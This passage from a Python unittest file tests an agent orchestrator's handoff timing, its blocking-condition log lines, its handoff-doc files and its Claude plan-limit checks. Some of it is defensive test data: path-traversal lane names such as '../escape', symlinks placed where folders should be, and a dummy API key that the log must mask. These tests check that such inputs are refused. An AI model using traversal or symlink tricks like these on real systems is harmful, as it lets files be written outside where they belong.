        for name, start in work.items():
            with self.subTest(name):
                self.setUp()
                self.report(150000)
                start(self.mine)
                self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))
                self.assertTrue(self.mine._moment())
                self.assertEqual(self.owner.calls, [])
                self.assertFalse(self.mine._off_now)

    def blocked_lines(self):
        return [n for n in self.owner.notes if "found no safe moment" in n]

    def test_a_due_handoff_with_no_safe_moment_says_what_blocks_it_in_one_log_line_once(self):
        self.mine.client = client = DetailClient()
        started = LATER - 700
        client.rows = [
            {"id": "toolu_01abc", "tool": "Bash", "title": "sleep 600 && " + "x" * 200, "worker": False,
             "started": started},
            {"id": "toolu_02def", "tool": "Task", "title": "Explore the repo", "worker": True, "started": started + 5}]
        client.work = [{"pid": 4242, "parent": 4100, "parent_command": "claude-agent-acp", "started": started + 9,
                        "command": "uv tool run docent-mcp --key sk-live-0123456789abcdef0123456789abcdef"}]
        client.turns, self.mine._kept = 1, (3, "receipt")
        self.mine._owed["m7"] = [{}, {}]
        self.mine._results.append(lanes._Result("m7"))
        self.report(150000)
        for _ in range(3):
            self.mine._listen_wait()
        [line] = self.blocked_lines()
        at = time.strftime("%H:%M:%S", time.localtime(started))
        self.assertIn("lane demo (due)", line)
        for named in ("turns_open = 1", "_owed = blocked steps owed a reply, cards m7 x2", "_results = 1: m7 pending",
                      "_kept = hand-over 3", "open_calls = 2:", '[id toolu_01abc, tool Bash, "sleep 600 && ',
                      "not a worker's, started " + at + "]", '[id toolu_02def, tool Task, "Explore the repo", a worker\'s',
                      "new_processes = 1: [pid 4242, started ", "parent 4100 \"claude-agent-acp\"]"):
            self.assertIn(named, line)
        self.assertIn("\u2026", line)                    # the long command is cut
        self.assertNotIn("x" * 81, line)
        self.assertNotIn("sk-live", line)                 # a key in a command line never reaches the log
        self.assertIn("--key ***", line)
        self.assertNotIn("\n", line)
        for quiet in ("_asking", "_requests", "_early", "_stray", "_gathering", "_late_work", "_cut_off", "asking =",
                      "cycle_open"):
            self.assertNotIn(quiet, line)                 # only the conditions that block are named

    def test_what_blocks_is_said_again_when_it_changes_and_every_ten_minutes_while_it_stays(self):
        self.mine.client = client = DetailClient()
        client.rows = [{"id": "t1", "tool": "Bash", "title": "make build", "worker": False, "started": LATER}]
        self.report(150000)
        real = acp.clock()
        moved = [0.0]
        with mock.patch.object(acp, "clock", lambda: real + moved[0]):
            self.mine._listen_wait()
            self.assertEqual(len(self.blocked_lines()), 1)
            moved[0] = lanes.HANDOFF_BLOCK_EVERY - lanes.HANDOFF_BLOCK_GAP
            self.mine._listen_wait()
            self.assertEqual(len(self.blocked_lines()), 1)          # the same, under ten minutes: not again
            moved[0] = lanes.HANDOFF_BLOCK_EVERY
            self.mine._listen_wait()
            self.assertEqual(len(self.blocked_lines()), 2)          # the same, ten minutes on: once more
            self.assertEqual(self.blocked_lines()[0], self.blocked_lines()[1])
            self.mine._listen_wait()
            self.assertEqual(len(self.blocked_lines()), 2)
            # a change within a minute of the last look waits for the next look, which says it
            client.work = [{"pid": 77, "parent": 5, "parent_command": "", "started": LATER, "command": "sleep 9"}]
            moved[0] += lanes.HANDOFF_BLOCK_GAP - 1
            self.mine._listen_wait()
            self.assertEqual(len(self.blocked_lines()), 2)
            moved[0] += 1
            self.mine._listen_wait()
            lines = self.blocked_lines()
            self.assertEqual(len(lines), 3)
            self.assertIn("new_processes = 1: [pid 77", lines[2])
            self.assertIn("open_calls = 1:", lines[2])
            # a process's start read a second apart (ps's elapsed time) is no change
            client.work = [dict(client.work[0], started=LATER + 1)]
            moved[0] += lanes.HANDOFF_BLOCK_GAP
            self.mine._listen_wait()
            self.assertEqual(len(self.blocked_lines()), 3)
            client.rows, client.work = [], []                       # nothing blocks: the moment, no line
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertEqual(len(self.blocked_lines()), 3)
            self.mine._looked = False
            client.rows = [{"id": "t1", "tool": "Bash", "title": "make build", "worker": False, "started": LATER}]
            self.mine._listen_wait()                                # blocked again by what blocked before: said again
            self.assertEqual(len(self.blocked_lines()), 4)

    def test_what_blocks_is_not_looked_at_again_within_a_minute(self):
        self.mine.client = client = DetailClient()
        client.rows = [{"id": "t1", "tool": "Bash", "title": "make build", "worker": False, "started": LATER}]
        self.report(150000)
        looks = []
        blockers = self.mine._blockers
        self.mine._blockers = lambda workers_ok: looks.append(workers_ok) or blockers(workers_ok)
        real = acp.clock()
        moved = [0.0]
        with mock.patch.object(acp, "clock", lambda: real + moved[0]):
            for _ in range(5):
                self.assertEqual(self.mine._listen_wait()[1:], (False, True))     # the decision is the check's
            self.assertEqual(len(looks), 1)
            moved[0] = lanes.HANDOFF_BLOCK_GAP
            self.mine._listen_wait()
            self.assertEqual(len(looks), 2)
        self.assertEqual(len(self.blocked_lines()), 1)

    def test_a_calls_id_and_a_workers_name_are_said_in_full(self):
        self.mine.client = client = DetailClient()
        ident, name = "toolu_01ABCDEFGHJKLMNPQRSTUVWX", "claude-sonnet-5-5-xhigh-irm-21-29"
        client.rows = [{"id": ident, "tool": "Bash", "title": "sleep 600", "worker": False, "started": LATER}]
        self.mine._workers["k1"] = {"name": name, "id": "w1"}
        self.owner.record.update("demo", handoff={"stage": "written", "since": LATER, "doc": None, "tries": 0})
        self.mine._listen_wait()
        [line] = self.blocked_lines()
        self.assertIn("lane demo (written)", line)
        self.assertIn("[id %s, tool Bash" % ident, line)
        self.assertIn("_workers = 1 running: %s" % name, line)

    def test_the_listen_checks_own_holds_are_said_too(self):
        self.report(150000)
        self.mine._handed_one = False
        self.mine._listen_wait()
        [line] = self.blocked_lines()
        self.assertTrue(line.endswith("blocked by: _handed_one = False (no card handed to the agent since it "
                                      "started)"), line)
        self.owner.notes.clear()
        self.mine._handed_one, self.mine._catch_up, self.mine._block_said = True, 2, None
        self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))
        [line] = self.blocked_lines()
        self.assertIn("_catch_up = 2 card(s) to take first", line)

    def test_nothing_is_said_while_nothing_is_due_or_for_a_step_that_can_go_on(self):
        self.mine.client = client = DetailClient()
        client.rows = [{"id": "t1", "tool": "Bash", "title": "make build", "worker": False, "started": LATER}]
        self.report(1000)
        self.mine._listen_wait()
        self.assertEqual(self.blocked_lines(), [])
        self.report(150000)
        self.mine._workers["k1"] = {"name": "builder", "id": "w1"}      # a due handoff's workers do not block it
        client.rows.append({"id": "t2", "tool": "Task", "title": "inside the worker", "worker": True, "started": LATER})
        self.mine._listen_wait()
        [line] = self.blocked_lines()
        self.assertIn("open_calls = 1: [id t1", line)               # the worker's own call is left out, as the check does
        self.assertNotIn("_workers", line)
        self.assertNotIn("t2", line)

    def test_processes_that_cannot_be_told_and_a_client_with_counts_only_are_named_too(self):
        self.mine.client = client = DetailClient()
        client.work = None
        self.report(150000)
        self.mine._listen_wait()
        [line] = self.blocked_lines()
        self.assertIn("new_processes = cannot be told", line)       # None blocks, as any count but 0 does
        self.owner.notes.clear()
        self.mine.client = counts = Client()
        counts.calls = 2
        self.mine._block_said = None
        self.mine._listen_wait()
        [line] = self.blocked_lines()
        self.assertIn("open_calls = 2", line)

    def test_a_due_handoff_looks_for_its_moment_with_no_listen_call_and_never_shortens_a_wait_with_no_step(self):
        self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))      # nothing is due
        self.report(150000)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))       # the moment may have come: no listen call is opened
        self.assertFalse(self.mine._off_now)                        # and looking takes no card away
        self.mine._moment()
        self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))      # taken: not again yet
        self.mine.client.turns, self.mine._kept = 1, (1, "receipt")     # a turn holding its card's claim
        self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))      # no handoff step: as any
        with mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", True):
            self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, False))
        self.mine.client.turns, self.mine._kept = 0, None
        self.assertEqual(self.mine._listen_wait(), (0, True, True))       # something ran since: looked for again

    def test_an_agent_just_started_takes_its_first_card_before_the_moment_is_looked_for(self):
        self.report(150000)
        self.mine._handed_one = False
        self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))
        self.mine._handed_one = True
        self.assertEqual(self.mine._listen_wait(), (0, True, True))

    def test_the_listen_calls_of_a_due_turn_hand_over_no_card_unless_an_answer_may_come_as_one(self):
        owed = {
            "nothing": lambda m: None,
            "a request that ended unanswered, which no turn waits on": lambda m: m._ended.add("m1"),
            "a request for the person's OK open": lambda m: setattr(m.client, "asks", 1),
            "a request waiting to be asked": lambda m: m._requests.append(object()),
            "a request asked on a card": lambda m: setattr(m, "_asking", object()),
            "an answer read off the board's state waiting for its claim": lambda m: m._early.update(m1=[]),
        }
        for name, start in owed.items():
            with self.subTest(name):
                self.setUp()
                with mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", True):
                    self.mine.client.turns, self.mine._kept = 1, (1, "receipt")    # a turn holding its card's claim
                    self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))    # not due
                    self.report(150000)
                    start(self.mine)
                    takes = name not in ("nothing", "a request that ended unanswered, which no turn waits on")
                    self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, takes))
                    self.mine._handed_one = False       # the turn of the card that started it: as any
                    self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, True))
                # a handoff that cannot go ahead takes cards as before
                self.mine._handed_one = True
                self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))

    def test_whatever_else_runs_leaves_a_due_lanes_listen_calls_handing_cards_over(self):
        # none of these ends with a turn's reply, so a call that handed no card would hold the lane's cards back for
        # as long as it runs (a background build, a worker, hours), and the board hands none while a claim is held
        work = {
            "a background command's tool call, no turn open": lambda m: setattr(m.client, "calls", 1),
            "a process a command started, no turn open": lambda m: setattr(m.client, "processes", 1),
            "steps owed a card, no turn open": lambda m: m._owed.setdefault("m1", []).append({}),
            "a worker's result waiting to be posted": lambda m: m._results.append(lanes._Result("m1")),
            "a turn whose claim the lane no longer keeps": lambda m: setattr(m.client, "turns", 1),
            "a turn holding its card's claim, for an agent that may hold a turn open for a worker until the next card":
                lambda m: (setattr(m.client, "turns", 1), setattr(m, "_kept", (1, "receipt")),
                           setattr(m.client, "background_subagents", False)),
        }
        for name, start in work.items():
            with self.subTest(name):
                self.setUp()
                with mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", True):
                    self.report(150000)
                    start(self.mine)
                    self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, True))
                    # a turn holding its card's claim beside it: that turn's calls hand none, but for an agent that
                    # may hold it open for a worker
                    self.mine.client.turns, self.mine._kept = 1, (1, "receipt")
                    held = not self.mine.client.background_subagents
                    self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, held))

    def test_after_a_doc_try_that_rolled_back_the_cards_that_waited_then_are_taken_first(self):
        class Api:
            def __init__(self, answer):
                self.answer, self.asked = answer, []

            def call(self, method, route, query=None, timeout=30):
                self.asked.append((method, route))
                if isinstance(self.answer, Exception):
                    raise self.answer
                return self.answer

        boxes = [{"id": "m1", "project": "demo", "queuePos": 1}, {"id": "m2", "project": "demo", "queuePos": 2},
                 {"id": "m3", "project": "demo", "queuePos": 0}, {"id": "m4", "project": "other", "queuePos": 1}]
        for answer, waiting in (((200, {"boxes": boxes}), 2), ((200, {"boxes": []}), 0), ((403, {"error": "no"}), 0),
                                ((200, None), 0), (lanes.cards.BoardError("the board did not answer"), 0)):
            with self.subTest(answer=answer):
                self.mine.api = Api(answer)
                self.assertEqual(self.mine._waiting_cards(), waiting)
                self.assertEqual(self.mine.api.asked, [("GET", "/state")])
        with mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", True):
            self.report(150000)
            self.mine.api = Api((200, {"boxes": boxes}))

            def rolled_back(mine):
                mine._handoff_back(1, 1, "its file is empty")
                return False

            self.owner.hand_off = rolled_back
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())
            self.assertEqual(self.mine._catch_up, 2)
            self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))     # cards, as any
            self.mine.client.turns, self.mine._kept = 1, (1, "receipt")
            self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))     # through turns too
            self.mine._catch_up = 0
            self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, False))
            # a moment that passes with no doc try counts nothing
            self.mine.client.turns, self.mine._kept = 0, None
            self.owner.hand_off = lambda mine: False
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())
            self.assertEqual(self.mine._catch_up, 0)
            # and becoming due anew forgets what was left
            self.mine._catch_up = 1
            self.report(1000)
            self.report(150000)
            self.assertEqual(self.mine._catch_up, 0)

    def test_a_moment_taken_for_workers_past_their_time_is_not_taken_again_until_something_ran(self):
        with mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", True):
            self.report(150000)
            marks = self.owner.record.get("demo")["handoff"]
            self.owner.record.update("demo", handoff={**marks, "stage": "winding", "notes": [], "late": False,
                                                      "wound": int(lanes.now()) - lanes.HANDOFF_FINISH - 1})
            self.mine._workers["k1"] = {"name": "alpha", "tag": None}
            self.assertTrue(self.mine._winding_late())
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())        # no handoff went ahead, and the workers are still late
            self.assertTrue(self.mine._winding_late())
            # cards, not the moment; winding workers, so the next look comes in HANDOFF_LISTEN seconds, not 2 minutes
            self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, True))
            self.mine.client.turns, self.mine._kept = 1, (1, "receipt")
            self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, False))
            self.mine.client.turns, self.mine._kept = 0, None
            self.assertEqual(self.mine._listen_wait(), (0, True, True))     # something ran since: looked for again
            # still winding with no worker left (a doc the plan's mark held back): the calls wait as any
            self.mine._looked = "late"
            self.mine._workers.clear()
            self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))

    def test_a_moment_before_the_agent_is_kept_among_the_running_is_looked_for_again_at_once(self):
        # brought back at the operator's start, its listen loop runs before Lanes keeps it as the lane's agent
        held = []
        self.owner.holds = lambda mine: bool(held)
        self.report(150000)
        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.owner.calls, [])           # not taken: hand_off would refuse one not kept there
        self.assertEqual(self.mine._listen_wait(), (0, True, True))     # and looked for again, not after a call
        held.append(True)
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.owner.calls, [True])

    def test_going_off_and_the_safe_moment_are_never_decided_together(self):
        self.report(150000)
        self.assertTrue(self.mine._settling.acquire(blocking=False))     # the quiet watch is deciding
        try:
            self.assertTrue(self.mine._moment())
            self.assertEqual(self.owner.calls, [])
        finally:
            self.mine._settling.release()
        self.mine._moment()
        self.assertEqual(self.owner.calls, [True])

    # -- parts of the handoff turn and the doc
    def test_the_handoffs_folder_is_the_lanes_own_in_the_operators_folder_for_this_account_alone(self):
        folder = self.owner.folder
        place = folder / "handoffs" / "site"
        self.assertEqual(lanes.handoff_folder(folder, "site", "My site: notes", LATER), (str(place.resolve()), None))
        for level in (folder / "handoffs", place):
            self.assertEqual(stat.S_IMODE(os.lstat(level).st_mode), 0o700, level)
        moc = place / "handover.md"
        self.assertEqual(stat.S_IMODE(os.lstat(moc).st_mode), 0o600)
        text = moc.read_text()
        day = time.strftime("%Y%m%d", time.localtime(LATER))
        self.assertTrue(text.startswith("---\ntags:\nlinks:\ncreated: %s\nupdated: %s\nstatus: perpetual\n"
                                        "importance: medium\n" % (day, day)), text)
        self.assertIn('description: "The list of the handoff docs written for the project My site: notes, one link',
                      text)
        self.assertTrue(text.endswith("---\n\n# Handoffs of My site: notes\n\n"), text)
        # made again, a folder others could open is for this account alone again, and its list is left as it is
        os.chmod(place, 0o755)
        moc.write_text(text + "- [[kept]]\n")
        self.assertEqual(lanes.handoff_folder(folder, "site", "site", LATER + 86400), (str(place.resolve()), None))
        self.assertEqual(stat.S_IMODE(os.lstat(place).st_mode), 0o700)
        self.assertEqual(moc.read_text(), text + "- [[kept]]\n")
        # one folder per lane: another lane's is beside it
        self.assertEqual(lanes.handoff_folder(folder, "other", "other", LATER)[0],
                         str((folder / "handoffs" / "other").resolve()))
        # a link, or a file, in its place is refused and left as it is, and nothing is written where a link leads
        outside = Path(tempfile.mkdtemp(prefix="operator-handoff-outside-", dir="/tmp")).resolve()
        self.addCleanup(shutil.rmtree, outside, True)
        (folder / "handoffs" / "linked").symlink_to(outside)
        path, why = lanes.handoff_folder(folder, "linked", "linked", LATER)
        self.assertEqual((path, why), (None, "something other than a folder is in the place of %s"
                                       % (folder / "handoffs" / "linked")))
        self.assertEqual(list(outside.iterdir()), [])
        (folder / "handoffs" / "plain").write_text("a file")
        self.assertIsNone(lanes.handoff_folder(folder, "plain", "plain", LATER)[0])
        self.assertEqual((folder / "handoffs" / "plain").read_text(), "a file")
        # a name that is not a lane's names no folder
        for lane in ("../escape", "Upper", "", "a/b", None):
            self.assertEqual(lanes.handoff_folder(folder, lane, "x", LATER),
                             (None, "the lane's name cannot name its handoffs folder"), lane)
        self.assertFalse((folder / "escape").exists())

    def test_each_kept_doc_is_listed_once_in_handover_md_which_says_when_it_was_updated(self):
        place = Path(self.mine.handoffs)
        moc = place / "handover.md"
        first = place / "handoff-20261107-demo-opus-auto-0013.md"
        second = place / "handoff-20261108-demo-opus-auto-0913.md"
        later = LATER + 2 * 86400

        def day(at):
            return time.strftime("%Y%m%d", time.localtime(at))

        def listed():
            return [line for line in moc.read_text().splitlines() if line.startswith("- ")]

        self.assertIsNone(lanes.list_doc(str(first), "demo", LATER))
        self.assertIsNone(lanes.list_doc(str(first), "demo", later))      # once
        self.assertIsNone(lanes.list_doc(str(second), "demo", later))
        self.assertEqual(listed(), ["- [[%s]]" % first.stem, "- [[%s]]" % second.stem])
        text = moc.read_text()
        self.assertIn("\ncreated: %s\nupdated: %s\n" % (day(LATER), day(later)), text)
        self.assertEqual(stat.S_IMODE(os.lstat(moc).st_mode), 0o600)
        self.assertEqual(sorted(p.name for p in place.iterdir()), ["handover.md"])      # no temporary file left
        # a list the person changed keeps its words; one that is gone is made again with the line
        moc.write_text(text.replace("# Handoffs of demo", "# Handoffs of demo, with a note of the person's"))
        third = place / "handoff-20261109-demo-opus-auto-1013.md"
        self.assertIsNone(lanes.list_doc(str(third), "demo", later))
        self.assertIn("# Handoffs of demo, with a note of the person's", moc.read_text())
        self.assertEqual(len(listed()), 3)
        moc.unlink()
        self.assertIsNone(lanes.list_doc(str(second), "demo", later))
        self.assertTrue(moc.read_text().startswith("---\ntags:\nlinks:\ncreated: %s\n" % day(later)))
        self.assertEqual(listed(), ["- [[%s]]" % second.stem])
        # the operator lists only a doc in the lane's own handoffs folder: one an earlier operator kept in the
        # project's internal folder is listed nowhere, and nothing is written beside it
        owner = lanes.Lanes(str(self.owner.folder), "http://127.0.0.1:9", self.root / "agent.key")
        internal = self.project / "demo-internal"
        internal.mkdir()
        old = internal / "handoff-20261101-demo-opus-auto-1200.md"
        old.write_text(DOC)
        owner.list_doc("demo", str(old))
        self.assertEqual(sorted(p.name for p in internal.iterdir()), [old.name])
        self.assertNotIn(old.stem, moc.read_text())
        owner.list_doc("demo", str(first))
        self.assertIn("- [[%s]]" % first.stem, listed())
        # a link at handover.md is never followed: the file it names is left as it is
        target = self.root / "elsewhere.md"
        target.write_text("someone else's file\n")
        moc.unlink()
        moc.symlink_to(target)
        self.assertEqual(lanes.list_doc(str(first), "demo", later), "a link, not a file, is at handover.md")
        self.assertEqual(target.read_text(), "someone else's file\n")
        self.assertTrue(moc.is_symlink())

    def test_the_doc_is_named_for_the_day_the_lane_the_code_name_and_the_time_and_never_taken(self):
        folder = self.mine.handoffs
        at = time.localtime(LATER)
        first = os.path.join(folder, "handoff-%s-demo-opus-irm-15-1-auto-%s.md" % (time.strftime("%Y%m%d", at),
                                                                               time.strftime("%H%M", at)))
        self.assertEqual(lanes._doc_path(folder, "demo", "opus-irm-15-1", LATER), first)
        Path(first).write_text("taken")
        self.assertEqual(lanes._doc_path(folder, "demo", "opus-irm-15-1", LATER), first[:-3] + "-2.md")
        os.symlink("/nowhere", first[:-3] + "-2.md")       # a dangling link takes the name too
        self.assertEqual(lanes._doc_path(folder, "demo", "opus-irm-15-1", LATER), first[:-3] + "-3.md")
        self.assertTrue(lanes._doc_path(folder, "demo", None, LATER).endswith("-demo-agent-auto-%s.md"
                                                                              % time.strftime("%H%M", at)))

    def test_a_doc_is_kept_only_as_a_readable_text_file_of_at_most_200_kb(self):
        folder = Path(self.mine.handoffs)
        good = folder / "good.md"
        good.write_text(DOC)
        self.assertEqual(lanes._handoff_doc(str(good)), (DOC, None))
        cases = {"missing.md": (None, "no file was written at the path its turn named"),
                 "empty.md": ("  \n", "its file is empty"),
                 "big.md": ("x" * (200 * 1024 + 1), "its file is over 200 KB"),
                 "binary.md": (b"\xff\xfe\x00", "its file is not UTF-8 text"),
                 "folder.md": ("folder", "what is at the path its turn named is not a file"),
                 "link.md": ("link", "a link, not a file, is at the path its turn named")}
        for name, (content, why) in cases.items():
            path = folder / name
            if content == "folder":
                path.mkdir()
            elif content == "link":
                path.symlink_to(good)
            elif isinstance(content, bytes):
                path.write_bytes(content)
            elif content is not None:
                path.write_text(content)
            self.assertEqual(lanes._handoff_doc(str(path)), (None, why), name)
        exact = folder / "exact.md"
        exact.write_text("y" * (200 * 1024))
        self.assertEqual(lanes._handoff_doc(str(exact))[1], None)

    def test_no_handoff_starts_near_the_claude_plans_limit(self):
        limits = self.root / "claude-limits.json"
        self.owner.limits_file = str(limits)
        claude = lanes.Orchestrator(self.owner, "demo", "claude", "demo-opus-20261110_000000Z", "",
                                    str(self.project), "demo")
        later = LATER + 3600
        with mock.patch.object(lanes, "now", lambda: LATER):
            self.assertIsNone(claude._limit_near())         # no file
            for windows, near in (({"five_hour": {"used_percentage": 98, "resets_at": later}}, ("five_hour", 98)),
                                  ({"seven_day": {"used_percentage": 99.5, "resets_at": later}}, ("seven_day", 99)),
                                  ({"five_hour": {"used_percentage": 97.9, "resets_at": later},
                                    "seven_day": {"used_percentage": 40, "resets_at": later}}, None),
                                  ({"five_hour": {"used_percentage": 100, "resets_at": LATER - 1}}, None),
                                  ({"five_hour": {"used_percentage": "98"}}, None)):
                limits.write_text(json.dumps(windows))
                self.assertEqual(claude._limit_near(), near, windows)
            limits.write_text(json.dumps({"five_hour": {"used_percentage": 99, "resets_at": later}}))
            self.assertIsNone(self.mine._limit_near())      # another agent: the file is Claude's plan
            self.owner.limits_file = None                   # an operator that names no limits file: no limit is read
            self.assertIsNone(claude._limit_near())

    def test_the_weekly_fable_window_counts_for_a_conversation_on_fable_alone(self):
        limits = self.root / "claude-limits.json"
        self.owner.limits_file = str(limits)
        claude = lanes.Orchestrator(self.owner, "demo", "claude", "demo-opus-20261110_000000Z", "",
                                    str(self.project), "demo")
        later = LATER + 3600
        fable = "seven_day_overage_included"
        with mock.patch.object(lanes, "now", lambda: LATER):
            limits.write_text(json.dumps({fable: {"used_percentage": 99, "resets_at": later}}))
            for word, near in (("opus", None), ("sonnet", None), ("haiku", None), (None, None),
                               ("fable", (fable, 99))):
                claude.word = word
                self.assertEqual(claude._limit_near(), near, word)
            claude.word = "fable"
            limits.write_text(json.dumps({fable: {"used_percentage": 98, "resets_at": later}}))
            self.assertEqual(claude._limit_near(), (fable, 98))
            self.assertIsNone(claude._limit_near(lanes.HANDOFF_LIMIT_STOP))      # not yet at the stop
            limits.write_text(json.dumps({fable: {"used_percentage": 100, "resets_at": LATER - 1}}))
            self.assertIsNone(claude._limit_near())                              # a window that reset counts as none
            # a model switched in place counts the window from the switch on, and not after it back
            limits.write_text(json.dumps({fable: {"used_percentage": 99, "resets_at": later}}))
            claude.word = "opus"
            self.assertIsNone(claude._limit_near())
            claude.word = "fable"
            self.assertEqual(claude._limit_near(), (fable, 99))
            claude.word = "opus"
            self.assertIsNone(claude._limit_near())
            # the five-hour and weekly windows count for each, on Fable or not
            for word in ("opus", "fable"):
                claude.word = word
                for window in ("five_hour", "seven_day"):
                    limits.write_text(json.dumps({window: {"used_percentage": 98, "resets_at": later},
                                                  fable: {"used_percentage": 10, "resets_at": later}}))
                    self.assertEqual(claude._limit_near(), (window, 98), (word, window))
                limits.write_text(json.dumps({"five_hour": {"used_percentage": 40, "resets_at": later},
                                              "seven_day": {"used_percentage": 39, "resets_at": later},
                                              fable: {"used_percentage": 33, "resets_at": later}}))
                self.assertIsNone(claude._limit_near(), word)
            # another agent reads no file, and neither does a lane whose operator names none
            claude.word = "fable"
            limits.write_text(json.dumps({fable: {"used_percentage": 99, "resets_at": later}}))
            self.assertIsNone(self.mine._limit_near())
            self.owner.limits_file = None
            self.assertIsNone(claude._limit_near())

    def test_a_fable_conversation_at_the_fable_window_says_so_in_the_log_once(self):
        limits = self.root / "claude-limits.json"
        limits.write_text(json.dumps({"seven_day_overage_included": {"used_percentage": 98, "resets_at": LATER + 3600}}))
        self.owner.limits_file = str(limits)
        claude = lanes.Orchestrator(self.owner, "demo", "claude", "demo-fable-20261110_000000Z", "",
                                    str(self.project), "demo")
        claude.word = "fable"
        claude.client = Client()        # it has no start_prompt: no turn may be sent
        claude.handoffs = self.mine.handoffs
        with mock.patch.object(lanes, "now", lambda: LATER):
            claude._usage({"sessionUpdate": "usage_update", "used": 150000, "size": 200000})
            for _ in range(2):
                self.assertIsNone(claude.write_handoff())
        said = [n for n in self.owner.notes if "did not start" in n]
        self.assertEqual(said, ["a handoff of lane demo did not start: the Claude plan's weekly Fable limit is at 98%, "
                                "at or above 98%; its conversation goes on"])
        self.assertEqual(self.owner.record.get("demo")["handoff"]["tries"], 0)
        # the wait while the plan's usage is at the mark is silent: the log says it, no reply does
        self.assertEqual(claude.notice.line(), "")

    def test_each_reason_a_handoff_does_not_start_goes_to_the_log_once(self):
        limits = self.root / "claude-limits.json"
        limits.write_text(json.dumps({"seven_day": {"used_percentage": 99, "resets_at": LATER + 3600}}))
        self.owner.limits_file = str(limits)
        claude = lanes.Orchestrator(self.owner, "demo", "claude", "demo-opus-20261110_000000Z", "",
                                    str(self.project), "demo")
        claude.client = Client()        # it has no start_prompt: no turn may be sent
        claude.handoffs = self.mine.handoffs
        with mock.patch.object(lanes, "now", lambda: LATER):
            claude._usage({"sessionUpdate": "usage_update", "used": 150000, "size": 200000})
            for _ in range(2):
                self.assertIsNone(claude.write_handoff())
            self.owner.limits_file = None
            skill, self.owner.handoff_instructions = self.owner.handoff_instructions, self.root / "no-skill.md"
            for _ in range(2):
                self.assertIsNone(claude.write_handoff())
            self.owner.handoff_instructions = skill
            shutil.rmtree(str(claude.handoffs))
            Path(claude.handoffs).write_text("a file, not a folder")
            for _ in range(2):
                self.assertIsNone(claude.write_handoff())
            claude.handoffs, claude._handoffs_why = None, "its agent offers no added folders for a session, so " \
                                                          "it was not given the project's handoffs folder"
            for _ in range(2):
                self.assertIsNone(claude.write_handoff())
        said = [n for n in self.owner.notes if "did not start" in n]
        whys = ("the Claude plan's weekly limit is at 99%, at or above 98%",
                "Facilitator's handoff instructions are missing",
                "something other than a folder is in the place of %s" % (self.owner.folder / "handoffs" / "demo"),
                "its agent offers no added folders for a session, so it was not given the project's handoffs folder")
        self.assertEqual(said, ["a handoff of lane demo did not start: %s; its conversation goes on" % why
                                for why in whys])
        # every reason but the plan's limit is told on the project's next reply, once each, in plain words
        self.assertEqual(claude.notice.line(), "\n\n".join(lanes.cards.no_handoff_line(why) for why in whys[1:]))
        self.assertEqual(claude.notice.line().count("Facilitator could not hand this conversation off"), 3)
        self.assertEqual(self.owner.record.get("demo")["handoff"]["stage"], "due")
        self.assertEqual(self.owner.record.get("demo")["handoff"]["tries"], 0)

    def test_a_project_where_no_doc_can_be_written_listens_as_any_does(self):
        self.report(150000)
        with mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", True):
            self.mine.client.turns, self.mine._kept = 1, (1, "receipt")
            self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, False))
            handoffs = Path(self.mine.handoffs)
            shutil.rmtree(str(handoffs))
            handoffs.write_text("a file, not a folder")
            self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))
            handoffs.unlink()       # a folder that went is made again in the same place, with its list
            self.assertEqual(self.mine._listen_wait(), (lanes.HANDOFF_LISTEN, False, False))
            self.assertTrue((handoffs / "handover.md").is_file())
            given, self.mine.handoffs = self.mine.handoffs, None        # a session opened without it
            self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))
            self.mine.handoffs = given
            self.owner.handoff_instructions = self.root / "no-skill.md"
            self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))

    def test_a_left_handoff_an_earlier_operator_wrote_is_due_when_picked_up_with_its_tries_and_a_written_one_is_left_to_its_steps(self):
        self.owner.record.update("demo", handoff={"stage": "left", "since": 1, "doc": None, "tries": 3})
        self.report(190000)
        marks = self.owner.record.get("demo")["handoff"]
        self.assertEqual((marks["stage"], marks["tries"]), ("due", 3))                  # tried again, tries kept
        self.assertEqual([n for n in self.owner.notes if "left" in n and "due" in n],
                         ["the handoff of lane demo was left by an earlier operator after 3 tries; it is due again and "
                          "tried at its next safe moment"])
        self.report(1000)
